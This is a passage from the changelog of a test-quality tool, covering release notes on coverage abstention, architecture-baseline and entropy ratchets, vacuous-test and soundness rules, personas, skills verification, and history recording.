  plus three testkit imports missing the `.js` extension the rest of the suite
  uses. `ts/test/typecheck-denominator.test.ts` fails if the include narrows or
  the exclusion widens.

- **Dependabot covers the ecosystems this repo actually has** (#752). The `pip`
  entry outlived the v6.0.0 deletion of `agent/` and failed
  `dependency_file_not_found` every weekly run from 2026-08-02 — red on `main`
  for three weeks over a language the repo no longer contains. Behind that
  noise, **no `npm` version-update entry had ever been configured**, so `ts/`,
  `npm/` and `agents/skills/` had zero scheduled dependency updates; the
  `npm_and_yarn` runs in the history are security updates raised off the
  advisory database, which need no config entry and made the gap look covered.

  `pip` is removed and the three npm directories are declared.
  `ts/test/dependabot-ecosystems.test.ts` now fails both ways: on an entry
  pointing at a directory with no such manifest, and on an npm lockfile with no
  entry.

- **`guardian pr-check` abstains on a zero coverage denominator instead of
  headlining a count** (#761). A run that resolved **no** coverage judged every
  file at the naming-heuristic tier and still printed
  `6 files need test coverage` — a sentence indistinguishable from a measured
  result, under a check most callers render green with `continue-on-error`.

  Guardian already abstained (exit 3), but on the wrong denominator: the
  **findings-eligible** count. A code PR whose lcov never reached the runner has
  plenty of eligible units and has still verified nothing, because
  "findings-eligible" and "coverage-verifiable" are different numbers. That gap
  is now its own test (`isCoverageAbstention`): coverage `unavailable` over a
  non-zero unit count, with every finding `heuristic`, exits 3 and headlines
  `abstained: no coverage data (N files judged heuristically)` on the sticky
  comment, `--format json`, the terminal, and the `--emit-analysis` record
  (`abstained: true`).

  The findings still render. They are useful advice; they are simply not a
  coverage verdict, and the count headline is what made a reader take them for
  one. A single coverage- or graph-verified finding proves the run measured
  something and keeps ADR 0009's "findings outrank abstention" precedence — the
  qualification is recorded in that ADR. A run with **no** findings is
  unchanged: #554 already replaced its headline with
  `no gaps found, but coverage was unavailable`.

- **The "added test asserts nothing" finding no longer fires when the assertion
  is outside the changed hunk** (#747). The heuristic scored a file's added
  lines as a whole, so retitling a test and editing its arrange/act lines read
  as "a test with zero assertions" whenever the `expect` one line below stayed
  context. Every finding in the run that produced the report was of this class,
  and a table of six confidently-worded wrong findings is what teaches reviewers
  to skip the comment.

  The span scored is now the **enclosing test block** of each changed line,
  resolved from the diff's own context lines: up to the nearest
  `it`/`test`/`def test_` declaration, down to the end of that block. A
  `describe` group does not count as a declaration, so an assertion-free test
  beside an asserting sibling is still caught, and the FP-3 rename guard now
  applies per block rather than per file. A changed line whose enclosing test
  **cannot** be resolved — a Playwright `setup(...)` fixture, a bare helper — is
  abstained on rather than reported, which is the #565 fixture exclusion falling
  out of the same rule.

- **The `refresh-baseline` label refreshes the baseline again** (#749). The
  workflow ran `harness check-arch --update-baseline --allow-regress --reason`,
  which at CLI 11.x writes a per-PR file under `.harness/arch/allowances/` and
  states plainly that `baselines.json stays byte-identical to the base` — then
  prints `Baseline updated successfully.` anyway. So a label named for a refresh
  wrote allowances, and the commit it pushed said
  `chore(ci): refresh arch baseline`. This was not undiscovered: the workflow's
  own comments described the CLI-11 behaviour, and #634's "no change is a
  FAILURE" guard had been _widened_ to accept an allowance rather than to catch
  one. A guard that watches `.harness/arch/` as a whole cannot fail for the
  reason it exists, because the wrong artifact satisfies it.

  `scripts/refresh-arch-baseline.mjs` now performs the refresh from the same
  `check-arch --json` report, and the guard watches `baselines.json`
  specifically. The script moves `metrics[<category>].value` and leaves
  `violationIds` untouched, so **no violation is banked** — the half of a
  wholesale refresh #689 was right to refuse. It refuses to _lower_ a value
  (that widens the gate and deserves a deliberate decision, not a label meant to
  accept growth) and separates its outcomes rather than collapsing them: exit 1
  means the report was read and no metric regressed, exit 3 means it could not
  read the report or would have had to invent a number. Eleven tests, including
  a mutation check that the `violationIds` assertion actually fails when a
  refresh banks violations.

- **The arch baseline floor tracks `main` again, so ordinary growth stops
  needing an allowance** (#736). `check-arch` measures against the higher of two
  numbers — the baseline widened by `architecture.regressionTolerance` (1% by
  default), and the highest per-PR allowance. The floor last moved on
  2026-08-10; the ceiling climbed to **32960**. A 5995 gap makes a 1% absorber
  worth **270**, so every PR that touched any source file had to hand-write an
  allowance, and `.harness/arch/allowances/` grew to 22 files whose bespoke
  justifications read as 22 people absorbing one stale constant. The absorber
  was never broken — it was a fraction of a number nobody refreshed. The floor
  is now 32960, which restores ~330 lines of automatic headroom: #731's +135 and
  #735's +24 would both have passed with no allowance at all.

  Only `metrics["module-size"].value` moved. `violationIds` is untouched, so
  **nothing was banked** — 1 new and 69 pre-existing violations, identical
  before and after. That is the half of a wholesale refresh #689 objected to,
  and it is avoidable. The 22 existing allowances are left in place as the
  record of who accepted what; they are inert now that the floor equals the
  highest of them.

  `ts/test/arch-baseline-freshness.test.ts` fails as soon as the gap outgrows
  the tolerance — it would have fired at ~270 rather than at 5995. Two mechanics
  found by probe and now recorded in `AGENTS.md`: the baseline is resolved from
  the **base branch**, not the worktree (deleting the file outright still
  reports `base=26965`), so a refresh only takes effect once it is on `main`;
  and `--update-baseline` writes an _allowance_ at CLI 11.x while printing
  `✓ Baseline updated successfully.`, so no command rewrites `baselines.json`.

## [7.1.0] - 2026-08-22

Thirty merged pull requests. Nothing here changes a command's contract, so this
is a minor — the one removal (`scripts/dogfood-record-run.mjs`) was repo-local
CI glue, replaced by the shipped `canary history record` it existed to
substitute for.

Two themes. The first is new capability: personas as a first-class engine
concept, soundness and vacuity rules in test-signal with promotion gated on
structured verdicts, executable checking of the commands skills document, and
history recording promoted out of CI glue into the product.

The second is the one worth reading the entries for — a sustained pass over
gates that were green without being sound. A traceability check that rendered a
percentage with no denominator, an entropy ceiling calibrated by a floating CLI
major that drifted 120 counts of slack into a gate four days after it was
deliberately tightened, an architecture gate reporting a baseline floor as
though it were a ceiling, a dead-link checker scanning files git ignores, a
version guard structurally incapable of firing on its own store's rows. Each was
found by asking what a passing result actually measured, and most now
**abstain** rather than pass when they cannot answer — the pattern ADR 0009
names and this release leans on heavily.

### Added

- **`canary migrate --adoption-report` — name the pieces of a half-finished
  overlay adoption.** The failure #459 reports is a repo that _looks_ adopted:
  overlay skills sit in `.canary/skills/`, no workflow was ever installed, the
  guardian never runs, and every surface stays quiet. The report answers for
  seven pieces in adoption order — `company_json`, `shape`, `path_pointers`,
  `overlay`, `skills`, `manifest`, `workflows` — so the first `missing` line is
  the step to fix. Three properties are load-bearing: it **writes nothing**
  (skill and workflow state comes from the same non-writing path `--check`
  uses); it **runs without an overlay**, because "no overlay is tracked" is
  itself the most common gap and refusing to report would hide it; and an
  **edited workflow counts as present**, because a consumer's CI is theirs — a
  workflow that differs from the template was adopted and then tuned, which is a
  freshness question, not an adoption gap. Only a declared template with no file
  at all is `missing`. Pieces the report cannot reach render as `unknown` and
  are never counted as verified, so `path_pointers` with nothing declared is an
  honest "cannot verify" rather than a finding against every repo happily using
  the template default. Exits `0` fully adopted, `1` pieces missing, `3` nothing
  verifiable. This closes the last open acceptance criterion on #459; install,
  shape-awareness, and portable paths shipped in v6.3.0 (#484). ([#459])

- **`canary history record <results-file> --suite <name>` — the history store
  finally has a writer.** `canary analyze` and `canary history` have always read
  `test-results/reports/history-v2.jsonl`; nothing in the product wrote it, so
  every consumer wanting a flake report had to author the NDJSON by hand, and
  the entire read surface — including the runs-vs-rows denominator design from
  [#508], whose whole purpose is telling a healthy fleet from an empty one — had
  only ever been exercised against synthetic fixtures. `record` converts a
  vitest `--reporter=json` report into one v2 run and appends it through the
  store, so it honours `--db-url` / `CANARY_HISTORY_DB_URL` as well as `--path`.
  Four things it deliberately does loudly: a report carrying **zero results
  abstains with exit 3** rather than appending an empty run (a 0/0 record is the
  denominator collapsing, not a passing suite; it carries a conformance-registry
  row); an **unrecognized report shape is refused** by name instead of being
  read as zero tests; a **duplicate `run_id` exits 1** instead of relying on the
  store's silent idempotent skip, and degrades to a "could not be verified" note
  on a backend that cannot report its run count; and the **`flaky: 0` caveat is
  printed** — vitest has no flaky status, so a retried-then-passed test is
  recorded as `passed`, which every flake report reads. `--repo` is inferred
  from `GITHUB_REPOSITORY` and exits 2 when it cannot be, rather than filing one
  team's runs under a hardcoded slug. Resolves [#538]; the interface it writes
  through is settled by ADR 0013 below.
- **ADR 0013 — the history store presents one async contract** ([#390]).
  `AsyncHistoryStore` is now the single contract for history consumers, and the
  synchronous `NdjsonHistoryStore` is demoted to an implementation detail behind
  `LocalAsyncAdapter`. The sync-facade option is infeasible in Node (there is no
  way to synchronously await a Promise short of `Atomics.wait` or a subprocess
  per query), and the split sync-local / async-remote option is the status quo
  that already produces `analyze`'s "`--db-url` is ignored" note — a capability
  check that always resolves to "local". Recorded as **proposed** pending
  maintainer sign-off. `AnalysisEngine` is the one remaining sync consumer;
  converting it is follow-up work.
- **Personas are a first-class engine concept, and the detected user level
  finally has a consumer.** Audience adaptation was hand-rolled in prose:
  `canary-edge-case-discovery` documented `--level sdet|junior|manual` with its
  own inference rules, `detectUserLevel` returned `sdet|manual|unknown`, and
  **no code read either** — the two vocabularies had already drifted apart, and
  the second one was computed on every `analyze_file` call and dropped on the
  floor. `ts/src/core/persona.ts` plus `ts/src/data/personas/registry.json`
  replace that with one definition skills consult: each audience carries an
  explanation `depth` (`terse` / `brief` / `guided`), preferred `formats`, and a
  `reasoning` switch. `resolvePersona` picks one from an explicit id, then a
  detected level that clears both registry floors, then the fallback, and always
  reports `source`, `reason`, and the detector's own `signals` — a skill that
  adapts its output owes the reader an answer to "why did you decide I was
  that?". The result rides along as an additive `persona` block on
  `analyze_file`, so nothing that read `environment` has to change. Overlays
  extend the vocabulary through `.canary/personas.json`, arbitrated by the same
  `precedence` contract that already resolves skill-name collisions ([#333]),
  rather than a second mechanism to learn. Three boundaries are decisions rather
  than omissions, and each is pinned by a test: **voice is not a persona field**
  — `voice/discovery.md` already resolves a named voice profile from its own
  config, and folding the axes together would make "terse, in a given voice"
  inexpressible, which was the live objection on [#462]; the **fallback is
  explanatory, never terse**, because most users will never configure this and
  under-explaining fails a manual tester silently where over-explaining merely
  annoys an SDET; and **`unknown` maps to no persona at all**, so a run that
  fired no signal cannot assert an audience nobody claimed.

  **The inference needs two floors, because a confidence floor cannot work
  alone.** The detector's confidence is `|sdet - manual| / total` — a _margin_
  between two tallies, not a probability — so one unopposed observation arrives
  at a perfect `1.0`, and a floor built on it screens genuine ties and nothing
  else. It would have waved through a single fact with total certainty attached,
  which is "confident and wrong": exactly the shape this repo keeps rooting out.
  So `minDetectionSignals` (2) requires two **independent** signals, counted by
  _kind_ rather than by length — the text before the first `": "` — so ten open
  TypeScript files are one observation restated, not ten facts. Below the floor
  the reason states how many signals were found rather than saying "no signal",
  because "too little evidence" and "no evidence" have different fixes; that is
  the same abstention-versus-absence discipline the gates use.

  Relatedly, `analyze_file` now re-derives the level **without** the file it was
  asked about. That path is the tool's own argument, not an observation of what
  the caller is working on, and counting it as evidence about the person let any
  `.ts` file in any project with a `package.json` clear the floor and strip
  every explanation out of the output. The `environment` block still reports it,
  so that contract is unchanged — only the persona declines to count it.

  One consequence, recorded rather than left to be discovered: **`manual` is no
  longer inferable through `analyze_file`.** A manual artefact was its only
  unopposed signal on that path, so `manual` is now reached by
  `CANARY_PERSONA=manual`. Since the fallback is explanatory, the failure is
  safe — a manual tester gets `junior`, never `sdet`. `CANARY_PERSONA` is read
  at the call site so the resolver stays pure, and it is **unrelated** to
  `canary doctor --audience`, which tags which overlay _checks_ run and ships no
  vocabulary of its own. ([#462], [#341])

[#333]: https://github.com/bop-clocktower/canary/issues/333
[#341]: https://github.com/bop-clocktower/canary/issues/341
[#462]: https://github.com/bop-clocktower/canary/issues/462

- **`canary promote-check` — promotion now gates on a structured verdict.**
  `canary-promote-test` referenced `harness:test-craft` as optional prose ("run
  it for a deeper quality audit") and had nothing machine-readable to gate on.
  [#477] was parked on that emit side; it is unblocked from the other direction
  — [#605] and [#612] emit exactly the structured per-test verdicts a gate
  needed, and they are deterministic. `ts/src/core/promotion-verdict.ts`
  composes them into six axes and answers the three decisions the issue left
  open. **Which gate:** `soundness`, `assertions` (`LINT-006`), `flakiness`
  (`FLAKE-001/002`) and `vacuity`; `selectors` and `maintainability` report. An
  8-axis gate would block nearly every promotion, which is the outcome the issue
  predicted. **What happens with no verdict:** `abstain`, exit 3, and the output
  says promotion was NOT approved — two zeros are guarded, an unparseable
  extension and a parseable file with no test declarations (a `promote` on the
  latter would walk an empty file into the committed suite). **Whether an LLM
  judgement may block:** no, and structurally rather than by convention —
  `VerdictSource` is a single-member union, so there is no field an LLM verdict
  could arrive in and quietly acquire authority. `VAC-002` blocks only at
  `annotated` fidelity, keeping a heuristic off the promotion gate while the
  author's own `// @covers` declaration still counts. The gate's three
  zero-denominator fixtures are rows in `ts/test/gate-conformance.test.ts`.
  ([#477])

- **Three test-design rules, with a per-rule enforcement verdict, in
  `AGENTS.md`.** Default paths, persistence removal, and realistic scale — each
  drawn from a specific shipped bug, and each labelled with what actually
  enforces it today rather than left to read as covered. Rules 1 and 2 are
  review questions; rule 3 is partly automated by
  `ts/test/guardian-comment-size-cap.test.ts`. Rule 1 in particular _looks_
  mechanical (enumerate options with defaults, cross-reference argv in tests)
  and the entry records why the cross-reference does not hold up — a test can
  reach a default through a testkit helper or a `deps` override, so a literal
  argv reader would report the best-tested commands as uncovered. Stating the
  gap beats shipping a checker with the `LINT-005` hit rate. ([#488])

- **`canary-cassandra` — vacuous-test detection, plus the `canary vacuity-check`
  command behind it.** A test with no assertions is easy to find and everyone
  already looks. The dangerous one has assertions that _cannot fail_: it has
  coverage, goes green, and goes green identically against the bug it was
  written to catch — three of those shipped in one cycle ([#486]) and every gate
  in the repo read all three as healthy. `VAC-001` (critical) flags an assertion
  identical to the value it checks; `VAC-002` flags a test that never references
  its target; `VAC-003` flags a test whose every assertion is an _absence_
  observed on a bystander rather than on the target, so nothing proves the
  operation ran at all. `VAC-002`/`VAC-003` carry an explicit fidelity ladder —
  `annotated` (`// @covers <symbol>`) over `import-inferred` — and a test whose
  target resolves at neither tier is recorded as a **skip with its reason**,
  never scanned-and-passed. Advisory: findings exit 0, matching the repo's
  advisory-first convention for a new detector ([#485]). A collapsed denominator
  is not advisory and exits 3, and **two** distinct zeros are guarded — no file
  matched, and files matched but held zero tests (a scanner that only checks the
  first prints a clean tick on the second). Measured across 3078 tests in this
  repo: **99 findings** (89 `VAC-002`, 10 `VAC-003`, **0** `VAC-001`) and 235
  recorded skips; triage of the residual `VAC-002` inference gap is [#705] and
  of the true positives [#706]. The detection lives in
  `ts/src/core/vacuity-scanner.ts` and is shared with the promotion gate rather
  than duplicated into a `.mjs` skill runtime — the third-half-enforcer risk
  [#605] names. ([#612])

- **Generated-test soundness rules (`SOUND-001/002/003`) in
  `static-linter.ts`.** A test can assert, pass, and still prove nothing — when
  the value it pins is one no correct implementation is obliged to produce.
  `SOUND-001` flags a non-deterministic value used as an _expectation_, both
  directly (`toBe(crypto.randomUUID())`) and through a variable tainted on an
  earlier line — the mode `FLAKE-003/004` structurally cannot see, because the
  assertion line itself is clean. `SOUND-002` flags exact equality against a
  fraction with no exact binary representation, exempting `0.5`/`0.25`/`1.125`
  by reducing the literal and testing the denominator for a power of two, so the
  rule fires only where exact equality is genuinely a bet on the arithmetic
  path. `SOUND-003` flags a ratio pinned to an integer, which never states
  whether the operation truncates (the realworld S4 integer/fractional
  precondition, one layer down). All three are `warning`, so `review-test` —
  which exits 1 only on `critical` — cannot turn a consumer's gate red the day
  they land; soundness blocks only at the promotion boundary. Extended in place
  rather than added as a third scanner, per the issue's own accepted risk.
  Measured on canary's 135-file suite: **1 finding, a true positive**
  (`environment-detect.test.ts:287` pins `1 / 3` as `toBe(0.333)`). ([#605])

- **`canary skills verify` — the skills' declared surface, checked against
  reality (closes [#487]; [#452] stays open).** A skill name is declared in up
  to six places: `agents/skills/<host>/<dir>/SKILL.md`, the flat
  `agents/skills/*.md` slash skills, `commands/*.md`, `agents/*.md`, and the
  per-host `agents/commands/` and `agents/agents/` trees. Each file is
  internally consistent, so every per-file assertion passes even when they
  disagree with each other or point at something deleted — the bug class behind
  [#465] (an architecture page describing an engine dropped four majors
  earlier), [#455] (an operator guide pointing at a file removed as dead code)
  and [#472] (a SKILL.md documenting a command that had never been executed).
  Two new engine modules close it:

  - `ts/src/core/skill-surfaces.ts` builds the cross-surface inventory and
    grades declarations against **resolvability** rather than a literal: a
    frontmatter `name:` that diverges from the directory docs invoke it by, a
    `cli:` target that is missing or lands at mode 0644 ([#478]), and a
    documented `canary skills run <name>` that reaches no discoverable skill. It
    reuses the same frontmatter parser discovery itself uses, because a checker
    with its own YAML subset would eventually disagree with the runtime it is
    auditing. It deliberately does **not** adjudicate divergent prose: [#452]'s
    triage settled that with no fixture-intent floor there is no principled
    culprit, and that half of the issue stays open.
  - `ts/src/core/skill-examples.ts` **executes** the commands the docs promise,
    discovery-driven rather than the per-skill `spawnSync` block [#480] copied
    across five test files ([#479]). Only help-shaped, placeholder-free `canary`
    invocations inside a shell fence are run — everything else is reported
    `unverifiable` **with its reason**, travelling in `GateResult.skipped` so it
    renders in every summary line and cannot quietly leave the denominator.

  The command reports **two denominators, never one**: folding them would let
  "80 surfaces checked" mask "0 examples executed". Wired advisory into
  `dogfood.yml`, where a collapsed denominator on either half is still a hard
  error — an abstention is not a finding of unknown precision, it is the check
  saying it measured nothing. Both halves carry rows in the gate-conformance
  registry, and every assertion in the two new suites was verified by mutation
  (11 mutants, 11 killed) rather than by the module merely being absent.

  First sweep of this repository: **80 surface declarations, 0 consistency
  findings; 33 documented examples, of which 4 executed clean and 29 are
  unverifiable; 1 finding** — `canary-shadow` declares a `cli:` and documents no
  runnable command, which is precisely the skill [#487] named as the live
  example. Verified against a known break: reverting `canary-blackhawk`'s exec
  bit is caught by both halves, the second reproducing [#472]'s exact symptom
  (`exit 1: (no output)`). That finding is reported, never fatal — the fix is
  tracked in [#707] along with the 29 unverifiable examples, because the corpus
  is written almost entirely in placeholder form and rewriting it is not this
  change.

  **Scope: this closes [#487] only.** [#452] is a different subject — generic
  UI-testing primitives, whose link half already shipped as
  `ts/src/analysis/reachability.ts`. What it contributed here is the design
  vocabulary this reuses (an outcome the checker is not entitled to assert on
  gets its own status, never folded into pass or fail) and the ruling that a
  disagreement set is reported without electing a winner. Both of its remaining
  halves stay open: the **controls half**, which needs a live browser so the
  engine can own classification but not observation, and the **cross-surface
  consistency check**, still parked on the divergence-attribution question its
  own triage asked to settle before any code.

- **`scripts/check_doc_links.mjs` — a dead-link gate that actually reports
  zero.** Harness's structural doc-drift check emits 27 findings on this
  repository and every one of them resolves fine for a reader: 24 come from
  `extractFileLinks` having no fence awareness (a link quoted inside a
  ` ```markdown ` fence gets resolved relative to the plan quoting it), and 3
  from `slugifyHeading` trimming before it hyphenates (`## 📖 Usage` slugs to
  `usage`, where GitHub produces `-usage`). Both defects live in
  `@harness-engineering/core` 11.1.1 and are filed upstream. The cost of a
  standing floor of 27 is that finding #28 — an actually dead link — is
  invisible, which is the cost [#676] was opened to remove. The new script
  re-implements the check correctly over 249 Markdown files (more than the drift
  check scans), takes no path allowlist, abstains with exit 3 rather than
  passing when it scanned nothing, and now measures **0** — after finding and
  repairing **five genuinely dead links that survived [#676]**: three
  `docs/adr/` targets orphaned by the move to `docs/knowledge/decisions/`, and
  two `docs/wiki/` links to `agents/skills/` missing a path segment. All five
  are reference-style definitions (`[label]: path`), a form the upstream
  detector does not read at all — so they were never among the 27, and a checker
  that read only `[text](path)` would have reported a confident zero over them.
  It is gated by `ts/test/doc-links.test.ts` inside `npm test`, so no new CI job
  or required-check entry was needed. The 27 are recorded as an accepted floor
  in ADR 0012 rather than muted via `entropy.drift.docPaths`, which is an
  allowlist and would have silently dropped every doc directory nobody
  remembered to name. ([#686])

[#390]: https://github.com/bop-clocktower/canary/issues/390
[#459]: https://github.com/bop-clocktower/canary/issues/459
[#508]: https://github.com/bop-clocktower/canary/issues/508
[#538]: https://github.com/bop-clocktower/canary/issues/538
[#477]: https://github.com/bop-clocktower/canary/issues/477
[#485]: https://github.com/bop-clocktower/canary/issues/485
[#488]: https://github.com/bop-clocktower/canary/issues/488
[#486]: https://github.com/bop-clocktower/canary/issues/486
[#566]: https://github.com/bop-clocktower/canary/issues/566
[#605]: https://github.com/bop-clocktower/canary/issues/605
[#612]: https://github.com/bop-clocktower/canary/issues/612
[#704]: https://github.com/bop-clocktower/canary/issues/704
[#705]: https://github.com/bop-clocktower/canary/issues/705
[#706]: https://github.com/bop-clocktower/canary/issues/706
[#676]: https://github.com/bop-clocktower/canary/issues/676
[#686]: https://github.com/bop-clocktower/canary/issues/686
[#703]: https://github.com/bop-clocktower/canary/issues/703
[#701]: https://github.com/bop-clocktower/canary/issues/701
[#711]: https://github.com/bop-clocktower/canary/issues/711
[#730]: https://github.com/bop-clocktower/canary/issues/730
[#725]: https://github.com/bop-clocktower/canary/issues/725

### Changed

- **The entropy ceiling drops 267 → 157 and the perf ceiling 245 → 233**,
  re-measured at `c8f412a` in a clean worktree under CLI 11.3.0 (147 and 225
  respectively). The entropy drop is an upstream false-positive fix, not a
  paydown, and was corroborated three ways before the ceiling moved: purely
  subtractive (31 files unflagged, **zero** newly flagged); a planted positive
  in a live, currently-clean file (three dead exports in
  `ts/src/core/pattern-matcher.ts` moved the total 147 → 150, ruling out the
  per-file-dedup reading the raw numbers otherwise fit); and a disappeared set
  dominated by shipped code in the test-only-consumer class ADR 0012 already
  documents. The perf baseline had drifted quietly too — recorded 237 at 11.1.1,
  actually 225 — and that move belongs to the 11.1.1 → 11.2.0 boundary, not to
  11.3.0. See the 2026-08-20 amendment to ADR 0012.

- **The entropy ceiling drops 291 → 267, and the headroom it documents is now
  enforced instead of merely described.** CI had been printing
  `findings are 34 under the baseline, please lower "maxFindings"` on every run
  — a ratchet that far under its own ceiling is a number nobody is holding. The
  count fell 281 → 257 with **no change to this repo**: the whole 24-finding
  `Documentation drift` category disappeared when the harness CLI floated 11.1.1
  → 11.2.0, which is the `extractFileLinks` fence-awareness defect #694 had been
  waiting on upstream. Measured both ways on the same commit in a clean
  worktree, with dead code unchanged at 10. Corroborated as an upstream fix
  rather than a detector going dark by the per-finding fence classification
  already recorded in ADR 0012 (56 occurrences, 56 fenced, 0 bare) and by
  `scripts/check_doc_links.mjs`, which is fence-aware, spans a larger
  denominator, is asserted strict-at-zero in the blocking suite, and does not
  move when the CLI floats. The baseline now declares `maxHeadroom`, which
  `scripts/entropy-ratchet.mjs` and `ts/test/entropy-ratchet.test.ts` both read
  — they had drifted to 25 and 10, making a gap of 11–25 a hard test failure the
  gate itself called fine, and the script's own nudge recommended the
  zero-headroom ceiling the baseline forbids. Six assertions guard the
  checked-in baseline, the load-bearing one being that `maxFindings` may never
  rise above its last committed value: every other check compares two fields of
  the same file, so raising the ceiling and editing `measuredCount` to match
  satisfied all of them — which is precisely the move the ratchet exists to
  prevent. Minor-version CLI drift remains undetected by design here and is
  tracked in #744. Closes #694.

- **Entropy paydown: 15 provably-dead exports removed, the ratchet ceiling
  lowered 297 → 291 and the measured count 296 → 281.** `main` measured 296
  against a 297 ceiling — one finding of headroom, with two finished branches
  waiting that needed three between them. The ceiling was **not** raised; real
  dead code was paid down instead. Thirteen of the fifteen are `export`-keyword
  removals on symbols still used inside their own module, so no code was deleted
  and nothing changed at runtime. Two are genuine deletions: the `scanFile` thin
  wrapper in the canary-savant and canary-blackhawk scanners, which no CLI and
  no test imported. Every candidate was verified live-or-dead through the two
  hops the analyzer cannot follow — the npm package's
  `require('../../dist/*.js')` test imports, and the `sync-gate-result.mjs`
  mirror that makes `skippedSuffix` look dead in `ts/src` while
  `npm/src/doctor.ts` uses the generated copy — which is why the 15 flagged
  `npm/src` exports were left alone. Re-measured 296 → 281 on the real tree; the
  before/after `--json` sets differ by exactly those 15 with zero additions.
  ([#703])

- **Twelve more identifiers renamed to say what they are at the import site.**
  The polish-tier remainder of the `naming-craft` pass whose five foundational
  findings shipped in #670. **Not a breaking change:** every name here is an
  internal module export, and `canary-test-cli` publishes only `./reporter` and
  `./package.json`, so nothing a consumer can import moves. The CLI surface is
  byte-identical, evidenced by a differential parity run of ten invocations
  through both builds. Four themes. Names that told you nothing across a module
  boundary got their domain back: `SOURCE` → `ANALYSIS_SOURCE` (matching the
  sibling `ADJUDICATION_SOURCE`; the emitted `source` string value is
  unchanged), `render` → `renderFindings`, and `probe` → `probeFramework`. Names
  that broke a convention the repo had already established rejoined it:
  `channelAvailable` → `isChannelAvailable` (thirteen sibling `is*` predicates),
  `CliExit` / `WatchInterrupt` → `CliExitError` / `WatchInterruptError` (six of
  ten `extends Error` classes already carried the suffix), and
  `resolveHeuristic` → `resolveFromHeuristic` (siblings `resolveFromReport`,
  `resolveFromGraph`). Two constants claimed to be private while being exported;
  since both cross a module boundary by design, the contradiction is resolved in
  favour of the modifier: `_CONFIG_PROBES` → `CONFIG_PROBES` and
  `_WORKSPACE_SKIP_DIRS` → `WORKSPACE_SKIP_DIRS`. And the vague ones named their
  subject: `inferPlaywrightShape` → `inferPlaywrightTestType`,
  `buildFlakyReport` → `buildFlakyTestsReport`, `buildSpikesReport` →
  `buildFailureSpikesReport`. Separately, the `*Cmd` handler family in
  `cli-commands.ts` was made internally consistent in one sweep rather than
  piecemeal: `frameworksCmd` → `listFrameworksCmd` and `recommendCmd` →
  `recommendFrameworkCmd` (a bare plural noun and a verb with no artifact, in a
  family where every other member names its command), while `overlayStub` and
  `doctorStub` became `overlayCmd` and `doctorCmd` — "Stub" encoded a build
  status into a public name that will outlive the stub. No test was edited
  beyond the identifier substitution itself; the suite passing unchanged is the
  verification. ([#671])

[#671]: https://github.com/bop-clocktower/canary/issues/671

### Removed

- **`scripts/dogfood-record-run.mjs`, replaced by `canary history record`.** The
  script was CI glue that converted vitest JSON into a v2 history record for the
  `dogfood.yml` fleet-health job; the capability it provided was a genuine
  product gap, and leaving it in place alongside the new subcommand would mean
  two writers of one store drifting apart. `dogfood.yml` now calls the shipped
  command, so the fleet-health job dogfoods the product rather than repo-local
  glue, and the script is gone from both `entropy.entryPoints` and
  `performance.entryPoints`. Behaviour differences worth knowing: the record is
  now written by the store's own serializer, so per-test rows carry
  `run_id`/`suite`/`repo`/`test_file` (the script omitted them, which left
  `suite` empty in flake rows); a zero-result report exits **3** rather than 1;
  and the repo slug is inferred from `GITHUB_REPOSITORY` instead of defaulting
  to `bop-clocktower/canary`. Rows written this way also carry `schema_version`,
  which the script never wrote — that came later in this same release window,
  when `serializeLocalRecord` began stamping it so the reader's version guard
  could fire on the store's own rows (see the `serializeLocalRecord` entry under
  **Fixed**). ([#538])

### Fixed

- **Both absolute ratchets abstain when the CLI that measured them is not the
  CLI that set their ceiling** (#744). The workflows pin
  `@harness-engineering/cli@11` — a floating major — so the analyzer behind
  every absolute count changes with no commit to this repo. It happened twice.
  11.1.1 → 11.2.0 moved entropy 281 → 257, and 11.2.0 → 11.3.0 moved it 257 →
  **147** while the ceiling stood at 267: for four days, a gate that had just
  been deliberately tightened would have needed a 45% increase in entropy to
  turn red. Every offline guard was green throughout, because they compare the
  baseline against itself and a floating **minor** clears a **major** check by
  construction. `harness-quality.yml` now resolves the pin at run time and
  passes `--cli-version` to both ratchets, which exit 3 (abstained, per
  ADR 0009) on any disagreement — including a caller that does not say which
  version it ran. Abstention rather than failure is deliberate: the tree may be
  fine, but the number is not commensurable with the ceiling, so there is
  nothing to compare.

- **Pre-commit markdownlint now resolves in a worktree, and the changelog no
  longer carries duplicated entries.** `core.hooksPath` is an absolute path into
  the main checkout, so every worktree runs `.githooks/pre-commit` — but both of
  its markdownlint probes were CWD-relative, and a worktree has no root
  `node_modules` of its own. A worktree created as a sibling
  (`../canary-<slug>`, the `AGENTS.md` convention) is also outside the directory
  chain `npx` walks upward, so it resolved nothing and the gate announced a
  skip; a worktree nested under the main checkout resolved by accident, which is
  worse, because the gate's coverage then depended on where the worktree
  happened to be created. The hook now falls back to the main checkout's
  install, located through the common git dir — the one path a linked worktree
  can always name — and the skip message names both roots instead of sending the
  reader to a repo root that already had the install. Not a false green either
  way: the skip announced itself (#650) and CI's `docs-lint` always gated the
  merge; what was lost was the fast local loop. Separately, `CHANGELOG.md`
  carried **two** duplicated `Unreleased` entries, one of them spliced
  mid-sentence into a headline correction by the merge in #714 — no existing
  gate could see them, because `MD024` is disabled here by design, prettier
  reformats without deduplicating, and the release audit passes both copies
  since both have a real PR behind them. `ts/test/changelog-hygiene.test.ts` now
  fails on a repeated bullet headline within a release section. ([#725])
- **canary-savant `SV002` can no longer be switched off by prose.** The rule
  pairs a class/all-scoped setup with its teardown, but only the setup half
  skipped comments — the teardown half asked `includes()` of the raw file. So
  any suite that merely _mentioned_ `afterAll` (or `teardown_class`) in a
  comment or a fixture string exempted itself from the rule, permanently and
  invisibly: a finding that is never generated never appears in the
  `N suppressed` line either, so a reader could not tell "this file has no leak"
  from "this file said the magic word". The exemption was trivially reachable by
  accident, since a comment explaining _why_ no teardown is needed is the most
  natural thing to write above such a `beforeAll` — which is exactly how it was
  found. Both halves now read the same code-only projection of the file
  (comments dropped, string contents blanked). This closes a false negative in a
  rule that runs `--strict` (blocking) in CI, the direction that hides real
  pollution. (#732)
- **canary-savant `SV003` recognises an in-test `try`/`finally` restore.** Only
  framework teardown hooks counted as restore regions, so the _tighter_ idiom
  was the one that got flagged: a `finally` that saves and restores keeps the
  global dirty for the try block only, rather than for the whole test. The
  workaround was an inline `savant-ignore` pragma on a line that was already
  correct, and pragmas do not expire — each one trains readers to treat the rule
  as noisy. JS `finally { … }` bodies (brace-balanced, string-aware, capped like
  the hook regions) and Python `finally:` suites (indentation-scoped) now count,
  and the pragma this cost `ts/test/canary-cli-coverage5.test.ts` is removed. A
  `finally` restoring a _different_ key still flags. (#733)

- **History rows are self-describing again: `serializeLocalRecord` stamps
